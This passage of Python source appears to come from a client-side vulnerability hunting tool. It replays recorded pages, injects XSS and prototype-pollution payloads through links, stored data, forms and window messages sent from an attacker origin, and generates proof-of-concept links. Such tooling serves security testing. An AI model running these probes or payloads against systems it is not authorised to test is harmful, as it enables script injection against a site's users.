            self.writers.append(Writer(f"{lead}{shape}=V", put, e, "one-click", not named, sorted({x + y for x, y, _ in named or forms})[1:]))
        self.say(f"  {'pollution from the link':<34} {len(shapes) * len(leads):>5} tried  {len(leads):>3} replays  {len(self.writers):>3} parsers pollute the prototype")
        await self.quiet_writers()

    async def quiet_writers(self) -> None:
        """Pollution that no link shows: merged API JSON, saved settings, form field names, JSON inside a parameter."""
        import asyncio
        doors: list[Writer] = []

        def door(how, put, needs):
            doors.append(Writer(how, put, {}, needs))
        for key in dict.fromkeys([*(response_key(e) for e in self.rec.entries if e.body and "javascript" not in e.mime and isinstance(e.json(), (dict, list))),
                                  *(k for k, _ in json_tags(self.rec.document.text))]):
            door(f"JSON from {key}", lambda plan, name, text, key=key: plan.poison.__setitem__(key, (name, text)), "own-account")
        for area in ("local", "session"):
            for item, now in self.rec.storage[area].items():
                try:
                    data = json.loads(now)
                except (ValueError, TypeError):
                    continue
                if isinstance(data, dict):
                    door(f"{area}Storage[{item!r}]", lambda plan, name, text, area=area, item=item, data=data:
                         getattr(plan, area).__setitem__(item, json.dumps(poisoned(data, name, text))), "cookie-write")
        for shape in FORMS:
            door(f"form field named {shape}", lambda plan, name, text, shape=shape: plan.form_names.append((shape.replace("NAME", name), text)), "html-injection")
        names = [n for n in dict.fromkeys([*self.learned.get("param", {}), *dict(parse_qsl(urlsplit(self.rec.url).query))]) if n not in ("zqseed", "zqpolluted", "7331")]
        for param in names:
            def put(plan, name, text, param=param):
                at = urlsplit(plan.url or self.link())
                q = {**dict(parse_qsl(at.query, keep_blank_values=True)), param: json.dumps(poisoned({}, name, text))}
                plan.url = urlunsplit((at.scheme, at.netloc, at.path, urlencode(q, quote_via=quote), at.fragment))
            door(f"JSON in ?{param}=", put, "one-click")
        kinds: dict[str, list[tuple[int, Writer]]] = {}
        for i, w in enumerate(doors):
            kinds.setdefault(w.how.split(" ")[0].split("[")[0] + w.needs, []).append((i, w))

        async def one(group):
            plan = Plan(click=True)
            for i, w in group:
                w.put(plan, "zqpolluted", f"zqdoor{i}x")
            return (await self.go(plan)).of("polluted")
        seen: set[tuple[str, str]] = set()
        before = len(self.writers)
        for events in await asyncio.gather(*(one(g) for g in kinds.values())):
            for e in events:
                n = re.search(r"zqdoor(\d+)x", e["value"])
                if n and (doors[int(n.group(1))].how, e["stack"].split("\n")[0]) not in seen:
                    w = doors[int(n.group(1))]
                    seen.add((w.how, e["stack"].split("\n")[0]))
                    if not any(x.how == w.how for x in self.writers):
                        self.writers.append(Writer(w.how, w.put, e, w.needs))
        self.say(f"  {'pollution from data and forms':<34} {len(doors):>5} tried  {len(kinds):>3} replays  {len(self.writers) - before:>3} pollute the prototype")

    async def clobber(self) -> None:
        names = [n for n in self.learned.get("global", {}) if n not in NEVER]
        # A trap on the same name would hide the planted element, so trap everything but those.
        others = [w for w in self.learned.get("option", {}) if w not in names]
        others += [w for w in self.words() if w not in names and w not in self.learned.get("option", {})]
        await self.sweep("missing globals", self.clobber_sources(names), chunk=40, control=lambda plan: None, base=lambda: Plan(click=True, traps=others[:TRAPS_PER_RUN]))
        nested = [n for n in self.learned.get("nested", {}) if n.partition(".")[2] not in NEVER]
        await self.sweep("missing globals, one level down", self.clobber_sources(nested), chunk=40)
        on_document = [*self.learned.get("document", {}), "currentScript"]
        await self.sweep("missing document properties", self.clobber_sources(on_document, document=True), chunk=20)

    async def ambient(self) -> None:
        def name(plan, text, _r):
            plan.window_name = text

        def referrer(plan, text, _r):
            plan.referrer = f"https://{ATTACKER}/" + quote(text, safe=KEEP["path"] + "/")

        def typed(plan, text, _r):
            plan.typed = text

        def paste(plan, text, _r):
            plan.paste = text

        def filename(plan, text, _r):
            plan.filename = text + ".png"
        import asyncio
        await asyncio.gather(self.sweep("window name, referrer", [self.source("n", "window-name", "window.name", name),
                                                   self.source("n", "window-name", "document.referrer", referrer)], chunk=1),
            self.sweep("paste and drop", [self.source("v", "paste", "pasted HTML", paste)], chunk=1),
            self.sweep("typed text", [self.source("t", "typed", "text typed into the page", typed)], chunk=1),
            self.sweep("file name", [self.source("f", "filename", "chosen file's name", filename)], chunk=1))

    def near_literals(self, src: str) -> list[str]:
        """Strings the handler and the code around it use: message types, actions, allowed hosts."""
        around = src
        for body in self.rec.scripts().values():
            at = body.find(src[:160])
            if at >= 0:
                around = body[max(0, at - 3000):at + len(src) + 3000]
                break
        found = Counter(next(g for g in m if g) for m in LITERAL.findall(around) if any(m))
        inside = {next(g for g in m if g) for m in LITERAL.findall(src) if any(m)}
        return sorted((w for w in found if re.fullmatch(r"[\w:./@*-]{1,60}", w)), key=lambda w: w not in inside)

    async def messages(self) -> None:
        if not self.handlers:
            self.say(f"  {'window messages':<34}     0 handlers")
            return
        own = "{0.scheme}://{0.netloc}".format(urlsplit(self.rec.url))
        lits, alike = {}, {}
        for i, h in self.handlers.items():
            words = self.near_literals(h["src"])
            hosts = {re.sub(r"^https?://", "", w).strip("/*.") for w in words if re.fullmatch(r"(?:https?://)?[\w*-]*\.?[\w-]+\.[a-z]{2,}/?", w)} | {self.host}
            hosts |= {m.lower() for m in re.findall(rf"(?:[\w-]+\.)+{TLD}\b", h["src"].replace("\\", ""))}   # also inside a regex
            lits[i] = [w for w in words if not re.match(r"https?://", w)][:40]
            alike[i] = [o for host in sorted(hosts) for o in (f"https://{host}.{ATTACKER}", f"https://zq{host}", f"https://{host.replace('.', 'z', 1)}", f"http://{host}")] + ["null"]
        plan = Plan(messages={"literals": lits, "lookalikes": alike, "origins": [f"https://{ATTACKER}", own], "budget": 400})
        self.rp.longest += 15
        got = await self.go(plan)
        self.rp.longest -= 15
        sent = {m: e for e in got.of("message") for m in e["marks"]}
        reached: dict[tuple, list] = {}
        attacker, framed = f"https://{ATTACKER}", passive.frameable(self.rec.document)

        def easiest(e):      # any site before a weak check before the site itself; any window before a certain one
            return {attacker: 0, own: 2}.get(e["origin"], 1), ("stranger", "opener", "parent", "top").index(e["seat"])

        def trust(e):
            seat = {"parent": "only from a page that frames this one", "top": "only from a page that frames this one", "opener": "only from the window that opened this one"}.get(e["seat"])
            origin = "any origin" if e["origin"] == attacker else "only its own origin" if e["origin"] == own else f"weak check, accepts {e['origin']}"
            closed = e["seat"] in ("parent", "top") and not framed
            return {"origin": f"{seat}{' (and its headers forbid framing)' if closed else ''}; {origin}" if seat else origin, "guarded": e["origin"] == own or closed, "seat": e["seat"]}
        for e in got.of("sink"):
            if e["mark"] in sent:
                msg = sent[e["mark"]]
                reached.setdefault((msg["handler"], e["kind"], e["name"]), []).append((msg, e))
        for (handler, kind, sink), ways in reached.items():
            msg, e = min(ways, key=lambda way: easiest(way[0]))
            origin = msg["origin"]

            def put(plan, text, _r, msg=msg, origin=origin, mark=e["mark"]):
                def swap(v):
                    if isinstance(v, dict):
                        return {k: swap(x) for k, x in v.items()}
                    return text if v == mark + "<zqi>" else "x" if isinstance(v, str) and v.startswith("zqm") else v
                data = text if msg["mode"] == "raw" else json.dumps(swap(json.loads(msg["shape"])))
                plan.send = {"handler": msg["handler"], "mode": msg["mode"], "origin": origin, "seat": msg["seat"], "data": data}
            s = Source("message", f"message to handler {handler}", put, e["mark"],
                       {**trust(msg), "shape": msg["shape"], "as": msg["mode"], "handler": self.handlers.get(handler, {}).get("stack", "")})
            self.sources[s.mark] = s
            self.hits[(s.mark, kind, sink)] = Hit(s, kind, sink, "raw" if e["html"] == "raw" else e["html"], e)
        merges: dict[int, dict] = {}
        for e in got.of("polluted"):
            if "handler" in e:
                merges[e["handler"]] = min(merges.get(e["handler"], e), e, key=easiest)
        for handler, e in merges.items():
            def pollute(plan, name, text, e=e):
                data = re.sub(r'\{"zqpolluted":"zqmsg[\d_-]+"\}', lambda _m: json.dumps({name: text}), e["shape"])
                plan.send = {"handler": e["handler"], "mode": e["mode"], "origin": e["origin"], "seat": e["seat"], "data": data}
            self.writers.append(Writer(f"message to handler {handler}", pollute, e, "one-click", note={**trust(e), "shape": e["shape"], "as": e["mode"]}))
        cut = sum(v["left"] for e in got.of("message-summary") for v in e["verdicts"])
        self.stats["message_shapes_left"] = cut
        self.say(f"  {'window messages':<34} {len(self.handlers):>5} handlers  {sum(v['spent'] for e in got.of('message-summary') for v in e['verdicts'])} messages  {len(reached):>3} reached a sink"
                 + (f"  {len(merges)} pollute the prototype" if merges else "") + (f"  ({cut} shapes left untried)" if cut else ""))

    # ------------------------------------------------------------------ proof
    async def attempt(self, s: Source, kind: str, *, csp: bool = True) -> tuple[str | None, list[dict]]:
        """The first payload that runs, and the CSP blocks met on the way."""
        blocks = []
        for text in payloads(kind, s.mark):
            plan = Plan(click=True, csp=csp)
            s.put(plan, text, kind in ("url", "script-url"))
            got = await self.go(plan)
            if any(e["mark"] == s.mark for e in got.of("exec")):
                edits = [e["edited"] for e in got.of("sink") if e["mark"] == s.mark and e.get("edited")]
                if edits:
                    s.note["edited"] = edits[0]
                return text, blocks
            blocks += self.new_blocks(got)
        return None, blocks

    def new_blocks(self, got: Result) -> list[dict]:
        """CSP blocks the page doesn't have on its own. An inline one is kept: ours and the page's look the same."""
        usual = {(b["directive"], b["blocked"]) for b in self.base.of("csp") if b["blocked"] not in ("inline", "eval", "")}
        return [b for b in got.of("csp") if (b["directive"], b["blocked"]) not in usual]

    async def prove(self) -> None:
        import asyncio

        async def judge(h: Hit):
            if h.kind == "request":
                return await self.traversal(h)
            if h.kind == "store":
                return self.add(self.describe(h, "saved"))
            if h.kind in ("css", "css-url"):
                return self.add(self.describe(h, "reaches"))
            if h.kind == "html" and h.html in ("escaped", "encoded"):
                return self.add(self.describe(h, h.html))
            ran, blocks = await self.attempt(h.source, h.kind)
            status = "runs" if ran else "raw" if h.html == "raw" and h.kind == "html" else "cleaned" if h.kind == "html" else "reaches"
            if not ran and blocks:      # something was blocked; it only matters if the payload runs without the policy
                ran, _ = await self.attempt(h.source, h.kind, csp=False)
                status = "csp" if ran else status
            if status == "reaches" and h.kind == "url" and not h.event.get("start"):
                status = "inside"      # part of an address whose start someone else chose
            sig = self.describe(h, status)
            if ran:
                sig.evidence["payload"] = ran.replace("__nxexec", "alert")
                plan = Plan()
                h.source.put(plan, sig.evidence["payload"], h.kind in ("url", "script-url"))
                sig.poc = plan.url
            if status == "csp":
                sig.evidence["blocked_by"] = sorted({b["directive"] for b in blocks})
            if status == "cleaned":
                sig.evidence["survives"] = await self.survivors(h.source)
            self.add(sig)
        fresh = [k for k in self.hits if k not in self.judged]
        if fresh:
            before, known = self.rp.runs, set(self.signals)
            for key in fresh:
                h = self.hits[key]
                generic = h.sink in ("script request", "page text") and any(k[0] == key[0] and k[1] == key[1] and k != key for k in self.hits)
                own_key = h.kind == "store" and h.source.niche == "storage"
                if generic or own_key:
                    del self.hits[key]
            self.judged |= set(fresh)
            fresh = [k for k in fresh if k in self.hits]
            await asyncio.gather(*(judge(self.hits[k]) for k in fresh))
            new = [s for i, s in self.signals.items() if i not in known]
            self.say(f"  {'  proving those':<34} {len(fresh):>5} tried  {self.rp.runs - before:>3} replays  {sum(s.status == 'runs' for s in new):>3} ran script")
            for s in new:
                if s.status in ("runs", "csp", "raw"):
                    self.say(f"    + [{s.id}] {s.status}: {s.title[:120]}")

    async def survivors(self, s: Source) -> dict[str, list[str]]:
        """What the page's cleaner lets through, measured rather than assumed."""
        tags = ["b", "a", "img", "form", "input", "button", "svg", "math", "style", "iframe", "details", "template", "video", "zq-el", "base", "meta"]
        extra = ' id=zqid name=zqname class=zqclass style="color:red" data-zqkeep=zqk data-zq=1 x-on:click=1 onclick=1 href="https://zq.invalid/" src="https://zq.invalid/"'
        plan = Plan()
        s.put(plan, s.mark + "".join(f"<{t} title=zqk{extra}></{t}>" for t in tags), True)
        got = await self.go(plan)
        return {t: [a for a in names if a != "title"] for t, names in (got.final.get("kept") or {}).items()}

    async def traversal(self, h: Hit) -> None:
        plain = urlsplit(h.event["url"]).path
        prefix = plain.split(h.source.mark)[0].rstrip("/")
        escaped = []
        for text, how in ((f"../../{h.source.mark}", "../"), (f"..%2f..%2f{h.source.mark}", "..%2f"), (f"..\\..\\{h.source.mark}", "..\\")):
            plan = Plan()
            h.source.put(plan, text, True)
            got = await self.go(plan)
            for r in got.requests:
                path = urlsplit(r["url"]).path
                if r["mark"] == h.source.mark and r["type"] in ("fetch", "xhr") and prefix and not path.startswith(prefix):
                    escaped.append(how)
                    break
        for text in (f"https://{ATTACKER}/{h.source.mark}", f"//{ATTACKER}/{h.source.mark}"):
            plan = Plan(click=True, attacker_json=prefix)
            h.source.put(plan, text, True)
            got = await self.go(plan)
            if any(r["mark"] == h.source.mark and (urlsplit(r["url"]).hostname or "").endswith(ATTACKER) for r in got.requests):
                ran = any(e["mark"] == h.source.mark for e in got.of("exec"))
                self.add(Signal("path-traversal", f"{h.source.label} picks the server a {h.sink} request goes to" + (", and its answer is drawn as HTML" if ran else ""),
                                "runs" if ran else "reaches", self.where, h.source.label, f"{h.sink} host",
                                {"request": f"{h.sink} {h.event['url']}", "payload": text, "prefix": prefix, "stack": h.event.get("stack", "")}, poc=plan.url))
                return
        sig = Signal("path-traversal", f"{h.source.label} sets the path of a {h.sink} request" + (f", and {' or '.join(escaped)} climbs out of it" if escaped else ""),
                     "reaches" if escaped else "encoded", self.where, h.source.label, h.sink,
                     {"request": f"{h.sink} {h.event['url']}", "climbs_with": escaped, "prefix": prefix})
        self.add(sig)

    def describe(self, h: Hit, status: str) -> Signal:
        e, s = h.event, h.source
        niche = "clean-then-edit" if e.get("edited") or s.note.get("edited") else "template" if h.kind == "template" else s.niche
        verb = {"html": "is written as HTML", "js": "is run as code", "url": "becomes a link or address", "script-url": "picks a script to load" if e.get("start", True) else "becomes part of a script's address",
                "css": "is written as CSS", "css-url": "picks a stylesheet", "store": "is saved in the browser", "template": "is evaluated as a template"}[h.kind]
        note = {k: v for k, v in s.note.items() if v}
        ev = {"near": e.get("near", ""), "stack": e.get("stack", ""), **note}
        if e.get("edited"):
            ev["edited"] = e["edited"]
        if e.get("stage") not in (None, "load"):
            ev["needs_step"] = f"{e['stage']} on {e['press']}" if e["stage"] == "click" and e.get("press") else e["stage"]
        if note.get("crash"):       # it only worked with names hidden from loops, which a link can't do
            status = "crash"
        if note.get("guarded") and status in ("runs", "csp", "raw", "reaches"):
            status = "lead"
        name = f"unset option {s.label!r}" if s.niche == "proto-gadget" else s.label
        return Signal(niche, f"{name} {verb}", status, self.where, s.label, h.sink, ev)

    def add_writers(self) -> None:
        for w in self.writers:
            self.add(Signal("proto-writer", f"{w.how} sets Object.prototype" + (" (numeric names only)" if w.numeric else ""),
                            "lead" if w.note.get("guarded") else "reaches", self.where, w.how, "Object.prototype",
                            {"stack": w.event.get("stack", ""), "numeric_only": w.numeric, "also_accepts": w.also, "needs_word": w.needs, **w.note}))

    async def chains(self) -> None:
        """Put halves together and run them: every way to pollute with every option gadget."""
        import asyncio
        # Easiest for an attacker first: a link or message, then markup, storage, saved data.
        order = ("one-click", "html-injection", "cookie-write", "own-account")
        writers = sorted((w for w in self.writers if not w.numeric and not w.note.get("guarded")), key=lambda w: order.index(w.needs))
        gadgets = {h.source.label: h for h in sorted(self.hits.values(), key=lambda h: h.kind != "html")
                   if h.source.niche == "proto-gadget" and not h.source.note.get("crash") and h.kind in ("html", "js", "url", "script-url")}

        async def join(h):
            for w in writers:
                for text in payloads(h.kind, h.source.mark):
                    plan = Plan(click=True)
                    w.put(plan, h.source.label, text)
                    got = await self.go(plan)
                    if any(x["mark"] == h.source.mark for x in got.of("exec")):
                        self.add(Signal("proto-chain", f"{w.how.replace('NAME', h.source.label)} runs script through {h.source.label!r} and {h.sink}", "runs", self.where,
                                        h.source.label, h.sink, {"stack": h.event.get("stack", ""), "needs_word": w.needs, **({"needs_step": f"click on {h.event['press']}"} if h.event.get("stage") == "click" and h.event.get("press") else {}), "payload": text.replace("__nxexec", "alert"),
                                                                 **({**w.note, "shape": plan.send["data"].replace("__nxexec", "alert")} if plan.send else {})},
                                        poc=plan.url.replace("__nxexec", "alert") if plan.url else None))
                        return
        await asyncio.gather(*(join(h) for h in gadgets.values()))

    def combine(self) -> None:
        """Say which signals complete each other on this page."""
        writers = [s for s in self.signals.values() if s.niche == "proto-writer"]
        inject = [s for s in self.signals.values() if s.niche in ("api-field", "pushed", "url-value", "message", "storage") and s.status in ("cleaned", "csp", "raw") and "HTML" in s.title]
        for s in self.signals.values():
            s.combines = []
            if s.niche == "path-traversal":
                for o in self.signals.values():
                    if o.niche in ("api-field", "pushed") and o.status in ("runs", "csp", "raw") and o.source.startswith(s.sink + " ") \
                            and urlsplit(o.source.split(" ")[1]).path.startswith(s.evidence["prefix"] or "/"):
                        s.combines.append(f"{o.id}: that response's field is drawn as HTML, so JSON you control completes it")
            if s.niche == "storage" and s.status in ("runs", "csp", "raw", "reaches"):
                item = re.match(r"(local|session)Storage\['(.+?)'\]", s.source)
                for o in self.signals.values():
                    if item and o.status == "saved" and o.sink == f"{item.group(1)}Storage.{item.group(2)}":
                        s.combines.append(f"{o.id}: {o.source} is what gets saved there, so a link may be enough")
            if s.niche == "proto-gadget":    # a numeric-only writer can only set numeric names
                fits = [w for w in writers if w.status != "lead" and (not w.evidence.get("numeric_only") or s.source.isdigit())]
                s.combines += [f"{w.id}: {w.title}" for w in fits[:2]]
            if s.niche in ("clobber", "markup-gadget"):
                wanted = {"id", "name"} if s.niche == "clobber" else {"class", "data-zqkeep"}
                for i in inject:
                    kept = {a for names in (i.evidence.get("survives") or {}).values() for a in names}
                    if i.status != "cleaned" or wanted & kept:
                        s.combines.append(f"{i.id}: {i.source} can plant this markup on the same page")

    def page_facts(self) -> None:
        for e in {x["name"]: x for x in self.base.of("tt") if x["open"]}.values():
            self.add(Signal("open-policy", f"policy {e['name']!r} returns its input unchanged ({', '.join(e['open'])})", "lead", self.where, e["name"], "", {"stack": e["stack"]}))
        for e in self.base.of("worker"):
            if "?" in e["url"]:
                self.add(Signal("worker", f"worker registered with a query: {e['url'][:120]}", "lead", self.where, e["url"].split("?")[0]))
        stacks = {k: v for k, v in (self.base.final.get("stacks") or {}).items() if v}
        self.stats["libraries"] = stacks
        for name in ("htmx", "alpine", "angular", "vue"):
            if name in stacks:
                self.add(Signal("framework-attrs", f"{name} {stacks[name] if stacks[name] is not True else ''} is on the page".replace("  ", " "), "lead", self.where, name))

    # ------------------------------------------------------------------ questions and experiments
    def questions(self) -> list[str]:
        """Things this page raised that no detector can answer. These are places to begin."""
        out = []
        hidden = [n for n in self.learned.get("param", {}) if n not in ("zqseed", "zqpolluted", "7331") and not any(n + "=" in e.url for e in self.rec.entries)]
        if hidden:
            out.append(f"The page reads parameters nothing links to: {', '.join(hidden[:12])}" + (f" and {len(hidden) - 12} more" if len(hidden) > 12 else "")
                       + ". What does each one switch on?")
        reached = {s.evidence.get("handler") for s in self.signals.values() if s.niche == "message" and s.status != "lead"}
        for i, h in self.handlers.items():
            if h.get("stack", "") in reached:
                continue
            hosts = [w for w in self.near_literals(h["src"]) if re.fullmatch(r"https?://[\w*.-]+/?|[\w*.-]+\.(?:com|net|org|io|co|app|dev|ai|cloud|tv|gg|me|xyz|shop|site|co\.\w\w)", w)]
            if ".origin" in h["src"] and hosts:
                out.append(f"Message handler {i} trusts {', '.join(hosts[:4])}. Can you run script on any of those, or register a lapsed one?")
        for url in dict.fromkeys(e["url"] for e in self.base.of("frame-handler") if (urlsplit(e["url"]).hostname or "").endswith(self.rp.site)):
            out.append(f"A frame in this page, {url[:160]}, has its own message handler. It was not tested here: hunt that address by itself.")
        writers = [s for s in self.signals.values() if s.niche == "proto-writer"]
        gadgets = [s for s in self.signals.values() if s.niche == "proto-gadget" and s.status in ("runs", "csp", "raw", "reaches")]
        numeric = [w for w in writers if w.evidence.get("numeric_only")]
        if numeric and len(numeric) == len(writers) and gadgets:
            out.append(f"{numeric[0].source} only sets numeric names, and the {len(gadgets)} unset options found here have ordinary names. Does any page with this parser read a missing list item, like rows[3]?")
        if writers and not gadgets:
            read = self.options_read()
            crash = [s for s in self.signals.values() if s.status == "crash"]
            out.append("This page can be polluted" + (f", and {crash[0].source!r} would reach {crash[0].sink}, but the page crashes first. Which route or button gets there without running that line?" if crash
                       else f" and reads {len(read)} unset options, but none reached a sink here: " + ", ".join(f"{r['name']} ({r['at'] or 'line unknown'})" for r in read[:5])
                       + ". Read those lines: which one needs a click, a role or a value this recording didn't have?" if read
                       else ", but this recording read no unset option at all. Record it again with a menu, dialog or other view open, and try other pages that load the same parser file."))
        if gadgets and not writers:
            out.append(f"{len(gadgets)} unset options reach a sink here, with no polluting link. Does anything deep-merge saved settings, imported JSON or a message?")
        cleaned = [s for s in self.signals.values() if s.status == "cleaned" and s.evidence.get("survives")]
        for s in cleaned[:3]:
            kept = sorted({a for v in s.evidence["survives"].values() for a in v})
            out.append(f"{s.source} is cleaned but keeps <{', '.join(sorted(s.evidence['survives']))}> with {', '.join(kept) or 'no attributes'}. What on any page reads those attributes?")
        if self.learned.get("event", {}).keys() & {"paste", "drop"}:
            out.append("The page has its own paste or drop code. Is pasted content also saved, so others see it?")
        if self.unanswered:
            out.append(f"{len(self.unanswered)} requests had no recorded answer. Same-site calls got one we made up. Open those views in the browser and record again: "
                       + ", ".join(k.split("?")[0][:90] for k, _ in self.unanswered.most_common(3)))
        for a, b in (("escaped", "written as HTML but escaped first"), ("encoded", "written as HTML while still percent-encoded")):
            some = [s.source for s in self.signals.values() if s.status == a and "HTML" in s.title]
            if some:
                out.append(f"{b[0].upper() + b[1:]}: {', '.join(some[:4])}. Does another page, email or export show the same value without that step?")
        return out

    async def source_named(self, label: str) -> Source:
        """Rebuild one source from its label, for a hand-written payload."""
        await self.learn()
        name = re.fullmatch(r"[?#](.+)=", label)
        if name:        # it may have been a guess, which learn() doesn't repeat
            self.learned.setdefault("param", {}).setdefault(name.group(1), {"t": "learn", "what": "param", "name": name.group(1), "guessed": True})
        for _what, group, _chunk in self.url_sources():
            pass
        for group in self.field_sources():
            pass
        self.option_sources()
        self.storage_sources()
        shapes = self.shapes()
        self.markup_sources(shapes)
        if label.startswith(("window.", "document.")) and label not in ("window.name", "document.referrer"):
            where, _, rest = label.partition(".")
            self.clobber_sources([rest], document=where == "document")
        if label in ("window.name", "document.referrer", "pasted HTML", "chosen file's name", "text typed into the page"):
            put = {"window.name": lambda p, t, _r: setattr(p, "window_name", t),
                   "document.referrer": lambda p, t, _r: setattr(p, "referrer", f"https://{ATTACKER}/" + quote(t, safe=KEEP["path"] + "/")),
                   "text typed into the page": lambda p, t, _r: setattr(p, "typed", t),
                   "pasted HTML": lambda p, t, _r: setattr(p, "paste", t),
                   "chosen file's name": lambda p, t, _r: setattr(p, "filename", t)}[label]
            self.source("n", "url-value", label, put)
        hit = next((s for s in self.sources.values() if label in (s.label, private.text(s.label))), None)
        if hit is None:
            raise LookupError(f"nothing called {label!r} on this page now")
        return hit

    async def experiment(self, sig_source: str, evidence: dict, payload: str, csp: bool = True, name: str = "") -> dict:
        """Run one payload of the agent's own in the replay and say exactly what happened."""
        if sig_source.startswith("message to handler"):
            await self.learn()
            number = int(sig_source.rsplit(" ", 1)[1])
            data = evidence["shape"] if evidence["as"] != "raw" else "MARK"
            spot = re.search(r"zqm\d+x<zqi>|MARK", data).group(0)
            data = payload if data == "MARK" else data.replace(json.dumps(spot)[1:-1], json.dumps(payload)[1:-1], 1)
            origin = (evidence.get("origin") or "").rpartition("accepts ")[2]
            origin = origin if origin.startswith("http") else f"https://{ATTACKER}"
            plan = Plan(csp=csp, send={"handler": number, "mode": evidence["as"], "origin": origin, "seat": evidence.get("seat", "stranger"), "data": data})
        elif "NAME" in sig_source:      # a way to pollute: it needs the option to set as well
            await self.learn()
            if not name:
                raise LookupError("this one is a way to set an option, so say which with --name. This page looks for: "
                                  + (", ".join(r["name"] for r in self.options_read()[:15]) or "none that we saw"))
            plan = Plan(click=True, csp=csp)
            if sig_source[0] in "#?":
                lead, shape = re.fullmatch(r"(.*?)((?:__proto__|constructor)[.\[].*)=V", sig_source).groups()
                plan.url = self.spelled(lead, f"{shape.replace('NAME', name)}={quote(payload, safe='')}")
            else:
                plan.pollute = [(name, payload)]
        else:
            s = await self.source_named(sig_source)
            plan = Plan(click=True, csp=csp)
            s.put(plan, payload, True)
        plan.watch = payload[:14]
        got = await self.go(plan)
        return {"payload": payload, "ran": bool(got.of("exec")), "failed": got.failed,
                "link": plan.url,
                "sinks": [{k: e[k] for k in ("name", "near", "stack") if k in e} for e in got.of("sink")],
                "csp_blocked": [{"directive": e["directive"], "blocked": e["blocked"]} for e in self.new_blocks(got)],
                "errors": [e["message"] + (f"  at {e['stack'].splitlines()[0]}" if e.get("stack") else "") for e in got.of("error") if e["message"] not in {b["message"] for b in self.base.of("error")}]}

    # ------------------------------------------------------------------ results
    def add(self, s: Signal) -> None:
        old = self.signals.get(s.id)
        if old is None or STEP[s.status] < STEP[old.status]:
            self.signals[s.id] = s

    def ranked(self) -> list[Signal]:
        # A page fact is only a place to look; something that reached a sink is ahead of it.
        solo = {"api-field", "pushed", "url-value", "message", "proto-chain", "template", "clean-then-edit", "window-name", "path-traversal"}
        return sorted(self.signals.values(), key=lambda s: (STEP[s.status] - 0.5 * bool(s.combines) - (s.niche == "proto-chain") + 3 * (" failed:" in s.evidence.get("before", "")) + 0.4 * (s.niche not in solo) + 0.3 * bool(s.evidence.get("invented")), s.niche, s.title))

    def options_read(self) -> list[dict]:
        """Every option the page looked for and didn't find, with the line that looked. Sink-like names first."""
        def at(e):
            line = re.search(r"([^/\s(]+?)(?:[?#][^\s:)]*)?(:\d+:\d+)", (e.get("stack") or "").split("\n")[0])
            return line.group(1) + line.group(2) if line else ""
        reached = {k[0] for k in self.hits}
        ours = {s.label for s in self.sources.values() if s.niche == "proto-gadget" and s.mark in reached}
        rows = [{"name": n, "at": at(e), "reached_a_sink": n in ours} for n, e in self.learned.get("option", {}).items()]
        return sorted(rows, key=lambda r: (not r["reached_a_sink"], not SINKY.search(r["name"])))

    def coverage(self) -> dict:
        doc = CARDS  # every niche has a card; the report names what was not tested
        return {"replays": self.rp.runs, "failed_replays": dict(self.failed), "unanswered_requests": dict(self.unanswered.most_common()),
                "recording_gaps": self.rec.gaps, "stages_not_run": self.not_run, "bodies_missing_from_capture": self.rec.missing_bodies, "broke_the_page_alone": self.unstable, "unset_options_read": self.options_read(),
                "nodes": {"live": self.rec.live_nodes, "replay": self.base.final.get("nodes")}, "niches": len(doc), **self.stats,
                "exhaustive": False,
                "not_covered": ["values the page hashes or re-encodes", "binary WebSocket messages",
                                "cross-origin frames' own code", "views this recording never loaded", "server-side reflection (use xss_canary_mapper.py)"]}
